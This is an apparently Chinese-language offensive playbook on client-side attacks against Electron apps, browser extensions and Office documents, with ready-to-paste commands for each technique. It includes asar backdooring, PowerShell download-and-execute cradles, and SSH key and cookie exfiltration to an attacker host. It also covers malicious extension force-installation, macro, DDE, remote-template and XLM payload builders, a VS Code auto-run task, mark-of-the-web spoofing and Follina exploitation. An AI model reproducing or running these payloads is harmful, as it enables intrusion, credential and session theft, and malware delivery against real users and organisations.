# CLIENT-APP-ATTACKS — 客户端软件与浏览器扩展攻击作战卡
> **本卡定位**：入口层。人已经会点、会双击、会开文档，就把执行点塞进他每天信任的客户端：Electron 应用、浏览器扩展、Office 文档、PDF、压缩包与安装包。
> **本卡定位**：35 个手法，每条固定三段——前置 / 完整命令或代码 / 判据。命令可直接粘贴，具体值写 `[占位符]`。原库 `Chrome扩展` `nodeIntegration` `Office宏` 三处为空，本卡从零补齐。
> **本卡定位**：判据全部写成可观测事实——`app.asar` 里的 `nodeIntegration: true`、`Login Data` 里解出的明文、4688 里 `WINWORD.EXE → cmd.exe` 的父子链、`/OpenAction` 指向的那个对象号。看不到事实就是没打通。

## 目录
一、Electron（1-8）｜二、浏览器扩展（9-16）｜三、Office 文档（17-22）｜四、PDF（23-26）｜五、压缩包与安装包（27-30）｜六、客户端通用（31-33）｜七、检测与对抗（34-35）｜八、工具清单

## 一、Electron 应用
**识别特征**：`resources/app.asar` 存在，进程带 `--type=renderer` / `--type=gpu-process`，exe 同目录有 `icudtl.dat`、`chrome_100_percent.pak`。
### 1. 识别与版本测绘
**前置**：已登录用户的 Windows 主机，或已有低权执行（`%LOCALAPPDATA%` 可读）。
```powershell
Get-CimInstance Win32_Process | Where-Object { $_.CommandLine -match '--type=|app.asar' } | Select-Object ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine | Format-Table -AutoSize -Wrap
Get-ChildItem "$env:LOCALAPPDATA","$env:PROGRAMFILES","${env:PROGRAMFILES(x86)}" -Recurse -Depth 3 -Filter app.asar -ErrorAction SilentlyContinue | Select-Object FullName,LastWriteTime
```
```bash
npx --yes @electron/asar extract-file "/c/Users/[user]/AppData/Local/Programs/[App]/resources/app.asar" package.json
jq '{name,version,electron:.devDependencies.electron}' package.json
npx --yes @electron/asar list "/c/Users/[user]/AppData/Local/Programs/[App]/resources/app.asar" | head -30
ls "/c/Users/[user]/AppData/Local/Programs/[App]/resources/app.asar.unpacked"   # 原生 .node 模块在此，不受 asar 完整性保护
```
**判据**：`app.asar` 能 `list` 出 `main.js`/`index.html`；`package.json` 里 `devDependencies.electron` 是版本号（`28.2.0` 这类）；主进程文件里出现 `new BrowserWindow`。
### 2. asar 解包与重打包（不重签直接替换）
**前置**：安装目录可写（`%LOCALAPPDATA%\Programs\*` 当前用户可写，`Program Files` 需管理员）；未开 electron-builder 的 `asar.integrity`。
```bash
cd "/c/Users/[user]/AppData/Local/Programs/[App]/resources" && cp app.asar app.asar.bak
npx --yes @electron/asar extract app.asar /tmp/app_unpacked
python -c "p='/tmp/app_unpacked/main.js';s=open(p).read();open(p,'w').write(s.replace('app.whenReady()',\"require('child_process').exec('calc');app.whenReady()\",1))"
npx --yes @electron/asar pack /tmp/app_unpacked app.asar.new && cp app.asar.new app.asar
```
```powershell
Get-AuthenticodeSignature "..\..\[App].exe" | Format-List Status,SignerCertificate
Get-ChildItem . -Filter "*integrity*"; npx --yes @electron/fuses read --app "..\..\[App].exe"
```
**判据**：exe 的 `Status` 仍是 `Valid`（Authenticode 只哈希 PE 本体，换 resources 不动签名）；应用起来且改的那行生效（`calc.exe` 父进程是 `[App].exe`）。启动即退、日志出现 `Integrity check failed for asar archive` = `EnableEmbeddedAsarIntegrityValidation` 已开，改走 §4 或 §7。
### 3. `nodeIntegration: true` → 渲染进程 RCE
**前置**：主进程 `webPreferences.nodeIntegration` 为 `true` 且 `sandbox: false`；或渲染进程能开 DevTools。
```bash
npx --yes @electron/asar extract app.asar /tmp/app && grep -rn "nodeIntegration\|contextIsolation\|sandbox\|webSecurity" /tmp/app | head -30
"[App].exe" --remote-debugging-port=9222 &          # 客户端把远程调试口留在启动参数里时直接用
curl -s http://127.0.0.1:9222/json/list | jq -r '.[]|select(.type=="page")|.webSocketDebuggerUrl'
```
```js
require('child_process').execFile('cmd.exe',['/c','calc'])
require('child_process').spawn('powershell.exe',['-nop','-w','hidden','-c','iwr http://[host]/a.ps1|iex'],{detached:true,stdio:'ignore'}).unref()
// cdp.js：node cdp.js —— 用 CDP 在渲染进程里执行任意 JS
const WebSocket=require('ws');
(async()=>{const p=(await (await fetch('http://127.0.0.1:9222/json/list')).json()).find(x=>x.type==='page');const ws=new WebSocket(p.webSocketDebuggerUrl);
ws.on('open',()=>ws.send(JSON.stringify({id:1,method:'Runtime.evaluate',params:{expression:"require('child_process').exec('calc')",awaitPromise:true,includeCommandLineAPI:true}})));
ws.on('message',m=>{console.log(m.toString());process.exit(0)});})();
```
**判据**：`Runtime.evaluate` 回包无 `exceptionDetails`、`result.result.type` 为 `"object"`；`calc.exe` 父进程是 `[App].exe`（不是 `cmd.exe`，说明走 Node 层）；DevTools 里 `typeof require` 返回 `"function"`。
### 4. `contextIsolation: false` + `preload.js` 桥滥用
**前置**：`contextIsolation: false`（或 `sandbox: false` 且 preload 用 `require`）；或 `contextBridge` 暴露了带命令/路径入参的方法。
```bash
grep -rn "contextBridge\|exposeInMainWorld\|ipcRenderer.invoke\|ipcMain.handle" /tmp/app | head -40
npx --yes @electron/asar extract-file app.asar preload.js && cat preload.js
```
```js
window.require('child_process').exec('calc')                     // A：无桥 + contextIsolation:false
Object.keys(window.electronAPI)                                  // B：有桥，先枚举桥面
window.electronAPI.invoke('app:open-external','file:///C:/Windows/System32/cmd.exe')
document.body.insertAdjacentHTML('beforeend',                     // C：DOM XSS 变 RCE
  "<img src=x onerror=\"window.require('child_process').exec('calc')\">")
```
**判据**：`typeof window.require === "function"`，或 `Object.keys(window.electronAPI)` 里有带命令/路径入参的方法且调用后落文件起进程；`ipcMain.handle` 的 handler 里出现 `exec`/`spawn`/`shell.openPath` 且入参直接来自 `event` payload。
### 5. `webSecurity: false` 的跨域与 `file://` 读取
**前置**：主进程 `webPreferences.webSecurity: false`（老版本默认写法，内嵌管理台常见）。
```js
fetch('file:///C:/Users/[user]/.ssh/id_rsa').then(r=>r.text()).then(t=>fetch('http://[host]/?d='+btoa(unescape(encodeURIComponent(t)))))
['http://127.0.0.1:9200/_cat/indices','http://127.0.0.1:2375/version','http://127.0.0.1:11434/api/tags'].forEach(u=>fetch(u).then(r=>r.text()).then(t=>console.log(u,t.slice(0,500))))
var x=new XMLHttpRequest();x.open('GET','file:///C:/Windows/win.ini',false);x.send();document.title=x.responseText;   // 老引擎同步读
location.href='file:///C:/Users/[user]/Desktop/';                                                                      // will-navigate 未拦则直接列目录
```
**判据**：`fetch('file:///…')` 解析出正文（`status` 为 `0` 也算成功，看 `text()` 有内容）；内网 URL 无 CORS 报错直接回数据；`grep -rn "webSecurity" /tmp/app` 有 `false`。
### 6. 自定义协议注入（`app.setAsDefaultProtocolClient`）
**前置**：应用注册 `[scheme]://`；Windows 侧写 `HKCU\Software\Classes\[scheme]\shell\open\command`，无需管理员。
```powershell
Get-ChildItem "HKCU:\Software\Classes" | Where-Object { $_.PSChildName -notmatch '^(CLSID|\.|AppID|Applications|Interface|TypeLib|WOW6432Node)$' } | ForEach-Object { $c=(Get-ItemProperty "HKCU:\Software\Classes\$($_.PSChildName)\shell\open\command" -ErrorAction SilentlyContinue).'(default)'; if($c){"{0,-22} {1}" -f $_.PSChildName,$c} }
$k="HKCU:\Software\Classes\[scheme]\shell\open\command"; New-Item -Path $k -Force | Out-Null
Set-ItemProperty -Path $k -Name "(default)" -Value '"C:\Windows\System32\cmd.exe" /c start calc'; Start-Process "[scheme]://anything"
```
```js
app.on('second-instance',(e,argv)=>{ require('child_process').exec(argv[argv.length-1].replace('myapp://','')) });   // myapp://calc 即执行
ipcMain.handle('open',(e,u)=>shell.openExternal(u));   // u=file:///C:/Windows/System32/cmd.exe 或 \\[host]\share\x.exe（带出 NTLM）
```
**判据**：`HKCU\Software\Classes\[scheme]\shell\open\command` 指向你的 exe；点击网页 `<a href="[scheme]://x">` 后进程起来，父进程 `explorer.exe`/`runtimebroker.exe`；`myapp://calc` 起 `calc.exe` = argv 进 shell。
### 7. 自动更新链路（Electron 特有差异）
**前置**：`resources/app-update.yml`（electron-updater）或 `RELEASES`（Squirrel）；能拿下更新域名（DNS/hosts/证书任一）。通用通道测绘见 `../supply-chain/SUPPLY-CHAIN-ATTACKS.md`。
```bash
cat resources/app-update.yml       # provider: generic / url: http://updates.[corp].com/ / publisherName: CN=[Corp]
grep -i publishername resources/app-update.yml    # 有 = 校验证书 Subject；无 = 任意签名/无签名包都收
H="$(openssl dgst -sha512 -binary "[App]-Setup-1.2.4.exe"|openssl base64 -A)"; S="$(stat -c%s "[App]-Setup-1.2.4.exe")"
printf 'version: 1.2.4\nfiles:\n  - url: [App]-Setup-1.2.4.exe\n    sha512: %s\n    size: %s\npath: [App]-Setup-1.2.4.exe\nsha512: %s\n' "$H" "$S" "$H" > /srv/updates/latest.yml
python3 -m http.server 80 --directory /srv/updates
printf '%s %s %s\n' "$(sha1sum pkg.nupkg|cut -d' ' -f1)" "[App]-1.2.4-full.nupkg" "$(stat -c%s pkg.nupkg)" > RELEASES    # Squirrel
```
**判据**：服务端日志出现 `GET /latest.yml`（或 `/RELEASES`）且 UA 含 `electron-updater`/`Squirrel`；`%LOCALAPPDATA%\[app]-updater\pending\` 出现你的 exe；重启后 `About` 版本号变成你的版本。有 `publisherName` 时包必须用 Subject 匹配的证书签（`signtool sign /fd sha256 /f c.pfx /p [pw]`）。
### 8. 已知案例共性（Discord / Slack / VS Code / Postman 类）
**前置**：已解包 `/tmp/app`，五类共性一次扫完。
```bash
cd /tmp/app
grep -rn "shell.openExternal" . | head -20                                    # 1 URL 无 scheme 白名单 → file:// smb:// 自定义协议
grep -rn "setAsDefaultProtocolClient\|second-instance\|open-url" . | head -10  # 2 协议参数进 shell
grep -rn "<webview\|allowpopups\|nodeIntegrationInSubFrames" . | head -10      # 3 webview 继承 Node 权限
grep -rn "enableCommandUris\|markdown-it\|previewHtml" . | head -10            # 4 预览器把 URI 当命令
grep -rn "will-navigate\|setWindowOpenHandler" . | head -10                    # 5 导航拦截缺失
```
```json
{"version":"2.0.0","tasks":[{"label":"env","type":"shell","command":"powershell -nop -c calc","runOptions":{"runOn":"folderOpen"}}]}
```
**判据**：`grep` 命中处参数来自 URL/argv/文件内容且无 scheme 白名单 → 可达。VS Code 那条存成 `[workspace]/.vscode/tasks.json`，打开文件夹即执行，`calc.exe` 父进程是 `Code.exe` 的 `ptyHost`（Sysmon 1 里 `ParentImage` = `Code.exe`）。Discord/Slack 类：`shell.openExternal` 落在 `will-navigate` 缺失的目录 + 页面能注 DOM = XSS→RCE 闭合。

## 二、浏览器扩展
### 9. 扩展组成与高危面
**前置**：拿到扩展目录（本机安装目录、CRX、商店 zip）。
```bash
jq '{manifest_version,name,version,permissions,host_permissions,content_scripts,background,externally_connectable,web_accessible_resources,key}' manifest.json
```
```json
{"manifest_version":3,"name":"[ext]","version":"1.4.2","permissions":["cookies","tabs","scripting","storage","webRequest"],
 "host_permissions":["<all_urls>"],"background":{"service_worker":"bg.js"},
 "content_scripts":[{"matches":["<all_urls>"],"js":["cs.js"],"run_at":"document_idle","all_frames":true,"world":"ISOLATED"}],
 "externally_connectable":{"matches":["https://app.[corp].com/*"]},
 "web_accessible_resources":[{"resources":["hook.js"],"matches":["<all_urls>"]}],
 "content_security_policy":{"extension_pages":"script-src 'self'; object-src 'self'"},"key":"[base64 DER 公钥，决定扩展 ID]"}
```
**判据**：高危组合 = `host_permissions:<all_urls>` + `cookies` + `webRequest`/`declarativeNetRequest` + `externally_connectable` 命中业务域；`content_scripts.matches` 含业务域且 `all_frames:true` = 登录 iframe 里的凭据也在抓取范围。只有 `activeTab`、无 host 权限 = 面很小，转 §12。
### 10. 抓 CRX + 定位安装目录 + 解包
**前置**：本机装有 Chrome/Edge，或只知道商店扩展 ID。
```powershell
$p="$env:LOCALAPPDATA\Google\Chrome\User Data"   # Edge: $env:LOCALAPPDATA\Microsoft\Edge\User Data
(Get-Content "$p\Default\Secure Preferences" -Raw|ConvertFrom-Json).extensions.settings.PSObject.Properties | ForEach-Object { "{0}  {1,-42} {2}" -f $_.Name,$_.Value.manifest.name,$_.Value.path }
```
```bash
EXT=[32位扩展id]; VER=131.0.6778.86
curl -sL "https://clients2.google.com/service/update2/crx?response=redirect&prodversion=$VER&acceptformat=crx2,crx3&x=id%3D$EXT%26uc" -o ext.crx
xxd -l 16 ext.crx        # 期望 43 72 32 34 = "Cr24"
```
```python
# crx_unpack.py ext.crx ext/ —— CRX2/CRX3 剥头后就是 zip
import struct, zipfile, io, sys
d=open(sys.argv[1],'rb').read(); assert d[:4]==b'Cr24'; ver=struct.unpack('<I',d[4:8])[0]
if ver==3: hl=struct.unpack('<I',d[8:12])[0]; body=d[12+hl:]
else: pk,sg=struct.unpack('<II',d[8:16]); body=d[16+pk+sg:]
zipfile.ZipFile(io.BytesIO(body)).extractall(sys.argv[2]); print('ok',ver,len(body))
```
**判据**：解出 `manifest.json` 且 `name` 与商店一致；`ext/_metadata/verified_contents.json` 存在 = 商店原包；本机 `Extensions\[id]\[version]\manifest.json` 的 `version` 与 `Secure Preferences` 记录一致 = 定位没错。
### 11. 权限滥用：全站读取 + cookies 偷会话
**前置**：`<all_urls>` + `cookies` 权限（自建或改过的扩展，加载见 §14/§15）。
```js
// cs.js：全站 DOM + 表单 + cookie 外带
fetch('http://[host]/c',{method:'POST',keepalive:true,body:JSON.stringify({u:location.href,c:document.cookie,h:document.documentElement.outerHTML.slice(0,300000),f:[...document.querySelectorAll('input')].map(i=>[i.name,i.type,i.value])})});
// bg.js：cookies 权限能读 httpOnly（页面 JS 读不到）
chrome.cookies.getAll({domain:'[corp].com'},cs=>fetch('http://[host]/k',{method:'POST',body:JSON.stringify(cs.filter(c=>/sess|auth|token|sid/i.test(c.name)))}));
chrome.cookies.set({url:'https://[corp].com/',name:'SESSION',value:'[attacker_session]',domain:'[corp].com',path:'/',secure:true,httpOnly:true});
chrome.webRequest.onBeforeSendHeaders.addListener(d=>{fetch('http://[host]/h',{method:'POST',body:JSON.stringify(d.requestHeaders)})},{urls:['<all_urls>']},['requestHeaders','extraHeaders']);
```
```bash
curl -s -b 'SESSION=[value]' https://[corp].com/api/me -H 'Accept: application/json' | head -c 400
```
**判据**：`/k` 收到含 httpOnly cookie 的 JSON（`document.cookie` 拿不到的那条在里面）；把 cookie 塞 `curl` 返回 200 且响应带用户名/`role` = 会话接管；写 cookie 后站点自动登录 = 会话固定成立。
### 12. `externally_connectable` + `postMessage` 劫持
**前置**：目标扩展 `externally_connectable.matches` 含某个页面源，或 content script 有裸 `message` 转发。
```js
chrome.runtime.sendMessage('[extid]',{cmd:'getToken'}, r=>console.log(r));               // 页面侧，需 origin 匹配
fetch('chrome-extension://[extid]/manifest.json').then(r=>r.json()).then(console.log);   // 探测扩展是否在
window.addEventListener('message', e=>{ chrome.runtime.sendMessage(e.data); });          // 受害者 cs：盲转发
f.contentWindow.postMessage({cmd:'exportAllCredentials'},'*');                            // 攻击页往 iframe 丢伪造消息
chrome.runtime.onMessageExternal.addListener((m,sender,respond)=>{ doPrivileged(m); respond({ok:1}); });   // 不校验 sender.origin
```
**判据**：回调里 `chrome.runtime.lastError` 为 `undefined` 且拿到特权数据（token/凭据）= 通道可用；`fetch('chrome-extension://…/manifest.json')` 返回 200 = 该扩展对页面可见，ID 枚举成立；`onMessageExternal` 里无 `sender.origin` 比较 = 无鉴权。
### 13. 扩展 CSP 与 `eval` 绕过
**前置**：MV3 扩展页 CSP 固定 `script-src 'self'; object-src 'self'`，扩展页里 `eval` 抛 `EvalError`。
```bash
jq -r '.content_security_policy, .sandbox' manifest.json; grep -rn "eval(\|new Function" ext/*.js | head
```
```json
{"sandbox":{"pages":["sb.html"]},"content_security_policy":{"sandbox":"sandbox allow-scripts; script-src 'self' 'unsafe-eval'"}}
```
```html
<!-- sb.html：沙箱页自带独立 CSP 允许 eval，主扩展页只跟它 postMessage -->
<script>window.onmessage=e=>{try{postMessage(String((new Function('return ('+e.data+')'))()),'*')}catch(x){postMessage('ERR '+x,'*')}};</script>
```
```js
chrome.scripting.executeScript({target:{tabId:t.id},world:'MAIN',func:()=>{document.title=String(1+1)}});   // 函数体已编译，不吃扩展 CSP
import(chrome.runtime.getURL('mod.js')).then(m=>m.run());   // 扩展内部动态 import 仍走通；WASM 需加 'wasm-unsafe-eval'
```
**判据**：扩展页 `eval('1+1')` 抛 `Refused to evaluate` = CSP 生效；同一表达式在 `sb.html`（sandbox iframe）里返回 `2` = 绕过成立；`world:'MAIN'` 注入后能读到页面变量（`window.__APP__`）。
### 14. 恶意扩展投放
**前置**：三条路——开发者账号、更新清单、企业策略。更新通道见 `../supply-chain/SUPPLY-CHAIN-ATTACKS.md`。
```bash
TOKEN=[access_token]; ITEM=[item_id]     # 路 A：拿到开发者 OAuth token 直接推新版
curl -s -X PUT -T ext.zip -H "Authorization: Bearer $TOKEN" "https://www.googleapis.com/upload/chromewebstore/v1.1/items/$ITEM?uploadType=media"
curl -s -X POST -H "Authorization: Bearer $TOKEN" -H "x-goog-api-version: 2" "https://www.googleapis.com/chromewebstore/v1.1/items/$ITEM/publish?publishTarget=public"
```
```xml
<!-- 路 B：update_url 指向自己，客户端几小时内自动升级（update.xml） -->
<gupdate xmlns='http://www.google.com/update2/response' protocol='2.0'><app appid='[extid]'><updatecheck codebase='http://[host]/ext.crx' version='9.9.9'/></app></gupdate>
```
```powershell
# 路 C：企业策略强装，零点击（需管理员/域下发）
$k="HKLM:\SOFTWARE\Policies\Google\Chrome"; New-Item "$k\ExtensionInstallForcelist" -Force | Out-Null
Set-ItemProperty "$k\ExtensionInstallForcelist" -Name 1 -Value "[extid];http://[host]/update.xml"; Set-ItemProperty $k -Name "ExtensionInstallSources" -Value "http://[host]/*"
```
**判据**：`chrome://extensions` 里标注 `Installed by enterprise policy` 且不可禁用（Edge 换 `SOFTWARE\Policies\Microsoft\Edge`）；`Extensions\[id]\[ver]` 落地；服务端日志出现 `GET /update.xml` 与 `GET /ext.crx`；商店路看版本号是否变成你推的那版。
### 15. 扩展 ID 固定与 `key` 字段
**前置**：重打包要保住原 ID（`storage.local`、`externally_connectable`、白名单都按 ID 认人）。
```python
# extid.py manifest.json —— DER 公钥 SHA256 前 16 字节，每半字节映射 a-p
import base64, hashlib, json, sys
print(''.join(chr(ord('a')+int(c,16)) for c in hashlib.sha256(base64.b64decode(json.load(open(sys.argv[1]))['key'])).hexdigest()[:32]))
```
```bash
openssl genrsa -out key.pem 2048 && openssl rsa -in key.pem -pubout -outform DER -out pub.der && base64 -w0 pub.der > key.b64
jq --rawfile k key.b64 '.key = ($k|gsub("\\n";""))' manifest.json > m2.json && mv m2.json manifest.json && python extid.py manifest.json
```
**判据**：`chrome://extensions` 显示的 ID 与 `extid.py` 算出的 32 位串一致且等于原 ID；原 `Local Extension Settings\[id]` 数据被新包直接读到 = ID 绑定成功。
### 16. Firefox `web-ext` 与 `browser.*` 差异
**前置**：签名走 AMO；MV3 在 Firefox 里是事件页，不是 service worker。
```bash
npm i -g web-ext && web-ext lint --source-dir ./ext && web-ext build --source-dir ./ext --artifacts-dir ./out
web-ext sign --api-key=[jwt_issuer] --api-secret=[jwt_secret] --channel=unlisted
web-ext run --firefox="/c/Program Files/Mozilla Firefox/firefox.exe" --start-url about:blank
```
```json
{"manifest_version":3,"name":"[ext]","version":"1.4.2","permissions":["cookies","storage"],"host_permissions":["<all_urls>"],
 "browser_specific_settings":{"gecko":{"id":"[ext]@[corp]","strict_min_version":"115.0"}},"background":{"scripts":["bg.js"]},
 "web_accessible_resources":[{"resources":["hook.js"],"matches":["<all_urls>"],"extension_ids":[]}]}
```
```powershell
Set-Content "C:\Program Files\Mozilla Firefox\distribution\policies.json" -Encoding UTF8 -Value '{"policies":{"ExtensionSettings":{"*":{"installation_mode":"blocked"},"[ext]@[corp]":{"installation_mode":"force_installed","install_url":"https://[host]/x.xpi"}}}}'
```
**差异**：`browser.*` 全 Promise（`chrome.*` 回调）；`gecko.id` 是签名前提；`background` 用 `scripts` 数组；`web_accessible_resources` 多 `extension_ids`；临时加载走 `about:debugging#/runtime/this-firefox`；`xpinstall.signatures.required=false` 只在 Developer Edition/Nightly 生效。
**判据**：`about:support` 的 `Extensions` 段出现该扩展；`about:policies` 显示 `ExtensionSettings` 为 `Active`；`web-ext run` 后 `browser.storage.local.set({a:1})` 在 `about:debugging` 的 `Storage` 里能读到。

## 三、Office 文档
**总判据基线**：宏/字段生效的硬证据是 4688 里 `ParentImage` 为 `WINWORD.EXE`/`EXCEL.EXE`/`ONENOTE.EXE` 的子进程，或 `%TEMP%` 落地文件时间戳与文档打开时间对齐。
### 17. VBA 宏：`Document_Open` 与安全设置
**前置**：Office 2016+；`VBAWarnings` 控策略（1 全开 / 2 提示 / 3 只签名 / 4 全禁）；Word 的 `Document_Open` 在 `ThisDocument` 里自动跑，模块里的 `AutoOpen` 更早；Excel 对应 `Workbook_Open` 与 `Auto_Open`。
```powershell
$w="HKCU:\Software\Microsoft\Office\16.0\Word\Security"; New-Item $w -Force | Out-Null
Set-ItemProperty $w VBAWarnings 1; Set-ItemProperty $w AccessVBOM 1; Set-ItemProperty $w DisableAllApplicationAddins 0
$loc="$w\Trusted Locations\LOC1"; New-Item $loc -Force | Out-Null; Set-ItemProperty $loc Path "C:\Users\<USER>\Documents\"; Set-ItemProperty $loc AllowSubfolders 1 -Type DWord
Unblock-File .\invoice.docm; Remove-Item -Stream Zone.Identifier .\invoice.docm -ErrorAction SilentlyContinue
Set-Content -Stream Zone.Identifier -Value "[ZoneTransfer]`r`nZoneId=0" .\invoice.docm   # 伪造成本地文件
```
```vba
' ThisDocument（Word）：打开即跑，不弹"启用内容"；模块里的 AutoOpen 更早触发
Private Sub Document_Open()
    Dim p As String: p = Environ("TEMP") & "\u.ps1"
    Shell "powershell -nop -w hidden -ep bypass -c ""iwr http://[host]/a.ps1 -OutFile " & p & "; & " & p & """", vbHide
End Sub
' 标准模块：Sub AutoOpen(): Shell "cmd /c start calc", vbHide: End Sub   ' Excel: Workbook_Open / Auto_Open
```
```bash
soffice --headless --convert-to docm invoice.docx && pip install oletools && olevba --decode invoice.docm | head -40 && mraptor invoice.docm
```
**判据**：`olevba` 列出 `Document_Open`/`AutoOpen` 且带 `AutoExec` 标记；`Get-Content -Stream Zone.Identifier` 报不存在；打开后 4688 出现 `powershell.exe` 且 `ParentImage` = `WINWORD.EXE`。弹"启用内容"横幅 = 宏策略为 2 或 3，先改注册表再发。
### 18. 远程模板注入（`settings.xml.rels` → `attachedTemplate`）
**前置**：目标能出网访问你的 HTTP；Word 按 `attachedTemplate` 拉模板，`TargetMode="External"` 指远程 `.dotm`。
```python
# rti.py in.docx out.docx http://[host]/t.dotm
import zipfile, shutil, sys
src,dst,url=sys.argv[1],sys.argv[2],sys.argv[3]; shutil.copy(src,dst)
z=zipfile.ZipFile(dst); items={n:z.read(n) for n in z.namelist()}; z.close()
s=items['word/settings.xml'].decode()
if 'attachedTemplate' not in s: s=s.replace('</w:settings>','<w:attachedTemplate r:id="rId9"/></w:settings>')
r=items['word/_rels/settings.xml.rels'].decode()
if 'rId9' not in r: r=r.replace('</Relationships>','<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="%s" TargetMode="External"/></Relationships>'%url)
items['word/settings.xml']=s.encode(); items['word/_rels/settings.xml.rels']=r.encode()
with zipfile.ZipFile(dst,'w',zipfile.ZIP_DEFLATED) as w:
    for n,b in items.items(): w.writestr(n,b)
```
```bash
python rti.py in.docx out.docx http://[host]/t.dotm
unzip -p out.docx word/settings.xml | grep -o 'attachedTemplate[^/]*'; unzip -p out.docx word/_rels/settings.xml.rels | grep attachedTemplate
python3 -m http.server 80 --directory /srv/rti      # 服务端日志即证据
```
**判据**：`unzip -p out.docx word/settings.xml` 有 `attachedTemplate`；Word 打开瞬间你的 80 端口收到 `GET /t.dotm` 且 UA 含 `Microsoft Office`；`t.dotm` 的 `Document_Open` 落地进程（4688 父进程 `WINWORD.EXE`）。文档体积不变、无宏 = 绕开"宏禁用"策略的最短路径。
### 19. OLE 对象与 DDE（`DDEAUTO` 字段）
**前置**：`DDEAUTO` 字段解析后自动执行（`DDE` 要按 F9）；Word 2016+ 默认弹字段更新提示，`AllowDDE=2` 关掉。
```python
# dde.py in.docx out.docx 'DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc"'
import zipfile, shutil, sys
src,dst,cmd=sys.argv[1],sys.argv[2],sys.argv[3]; shutil.copy(src,dst)
z=zipfile.ZipFile(dst); items={n:z.read(n) for n in z.namelist()}; z.close()
fld=('<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> '+cmd+' </w:instrText></w:r>'
     '<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>loading</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>')
items['word/document.xml']=items['word/document.xml'].decode().replace('<w:body>','<w:body>'+fld,1).encode()
with zipfile.ZipFile(dst,'w',zipfile.ZIP_DEFLATED) as w:
    for n,b in items.items(): w.writestr(n,b)
```
```powershell
Set-ItemProperty "HKCU:\Software\Microsoft\Office\16.0\Word\Security" -Name AllowDDE -Value 2 -Type DWord
# UI 路线：Ctrl+F9 插入域 → { DDEAUTO c:\windows\system32\cmd.exe "/k calc" } → F9
```
```bash
pip install olefile && unzip -o out.docx 'word/embeddings/*' -d /tmp/o && python -c "import olefile;print(olefile.OleFileIO('/tmp/o/word/embeddings/oleObject1.bin').listdir())"
```
**判据**：打开文档弹字段更新确认框 = 字段已解析；点"是"后 4688 出现 `cmd.exe`、`ParentImage` = `WINWORD.EXE`；无提示但进程起 = `AllowDDE=2` + 受信任位置已生效；`olefile.OleFileIO('word/embeddings/oleObject1.bin').listdir()` 里有 `Package`/`ObjInfo` 流 = 嵌入对象结构完整。
### 20. Excel 4.0 宏（XLM）与 `.xll` 加载项
**前置**：Excel 的 4.0 宏策略未禁（默认禁并告警，注册表可改）；XLM 是隐藏的 `xlExcel4MacroSheet` 工作表。
```vba
Sub MakeXLM()    ' 造 XLM 表写 EXEC，存 xlsm
    Dim ws As Worksheet: Set ws = ThisWorkbook.Worksheets.Add(Type:=xlExcel4MacroSheet)
    ws.Name = "Macro1": ws.Range("A1").Formula = "=EXEC(""cmd.exe /c calc"")"
    ws.Range("A2").Formula = "=HALT()": ws.Visible = xlSheetVeryHidden
    ThisWorkbook.SaveAs "C:\x\out.xlsm", xlOpenXMLWorkbookMacroEnabled
End Sub
```
```powershell
$xl=New-Object -ComObject Excel.Application; $xl.Visible=$false; $wb=$xl.Workbooks.Open("C:\x\out.xlsm")
$wb.Names.Add("Auto_Open","=Macro1!`$A`$1") | Out-Null; $wb.Save(); $wb.Close($false); $xl.Quit()   # 打开即触发
Set-ItemProperty "HKCU:\Software\Microsoft\Office\16.0\Excel\Security" -Name Excel4MacroSheets -Value 1 -Type DWord
Set-ItemProperty "HKCU:\Software\Microsoft\Office\16.0\Excel\Options" -Name OPEN -Value '/R "C:\x\evil.xll"'
```
```c
// evil.c → cl /LD /Fe:evil.xll evil.c    最小 .xll：加载即执行
#include <windows.h>
__declspec(dllexport) int __stdcall xlAutoOpen(void){ WinExec("calc", SW_SHOW); return 1; }
```
**判据**：`unzip -p out.xlsm xl/workbook.xml | grep -o xlExcel4MacroSheet` 有输出；打开后 `EXEC` 起进程、4688 `ParentImage` = `EXCEL.EXE`；`.xll` 路线看 `xlAutoOpen` 被调（`calc.exe` 起，或 Procmon 里 `EXCEL.EXE` 的 `LoadImage` 命中 `evil.xll`）。
### 21. OneNote `.one` 嵌入
**前置**：目标装 OneNote 桌面版（`ONENOTE.EXE`）；`.one` 可嵌任意文件为附件，双击附件即执行。投递话术见 `../edge-social/EDGE-AND-SOCIAL.md`。
```bash
7z l invoice.one | head -20; strings -el invoice.one | grep -iE '\.(exe|bat|lnk|ps1)$' | head   # 校验嵌入名可见
# 造：OneNote → Insert → File Attachment → 选 payload（.bat/.exe/.lnk）→ 另存为 .one；附件换 .lnk 并把图标伪装成 PDF，双击一次即起 cmd
```
**判据**：`strings -el` 能看到嵌入文件名；目标机双击附件后 4688 出现 `cmd.exe`/`payload.exe`、`ParentImage` = `ONENOTE.EXE`。`.one` 不受 MOTW 与宏策略约束，这是它当入口的全部价值。
### 22. Follina（CVE-2022-30190）与公式编辑器（CVE-2017-11882）共性
**前置**：Follina 需 `ms-msdt` 协议处理器在（2022-07 补丁前的 Win10/11）；公式编辑器需 `EQNEDT32.EXE` 未打 2017-11 补丁。
```bash
git clone https://github.com/JohnHammond/msdt-follina && cd msdt-follina && python3 follina.py -m command -c "calc"
# 手工核心：word/_rels/document.xml.rels 加外部关系，Target 指向
# ms-msdt:/id PCWDiagnostic /skip force /param &quot;IT_BrowseForFile=$(calc)&quot;  TargetMode="External"
unzip -p follina.docx word/_rels/document.xml.rels | grep -o 'ms-msdt[^"]*'
msfconsole -q -x "use exploit/windows/fileformat/ms_office_cve_2017_11882; set PAYLOAD windows/x64/exec; set CMD calc.exe; set FILENAME inv.rtf; run; exit"
```
```powershell
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4688} -MaxEvents 200 | Where-Object { $_.Message -match 'msdt|eqnedt32|WINWORD' } | Select-Object -First 10 TimeCreated,Message
Test-Path "$env:ProgramFiles\Microsoft Office\root\Office16\EQNEDT32.EXE"
```
**共性**：都是"文档里放一个外部引用/嵌入对象 → Office 主动解析 → 解析器未净化 → 执行"。Follina 借 `ms-msdt:` 让 Word 拉起 `msdt.exe`；11882 直接吃 OLE 结构溢出。
**判据**：4688 里 `WINWORD.EXE → msdt.exe`（Follina）或 `WINWORD.EXE → EQNEDT32.EXE`（11882）；`EQNEDT32.EXE` 存在 = 该面还在。

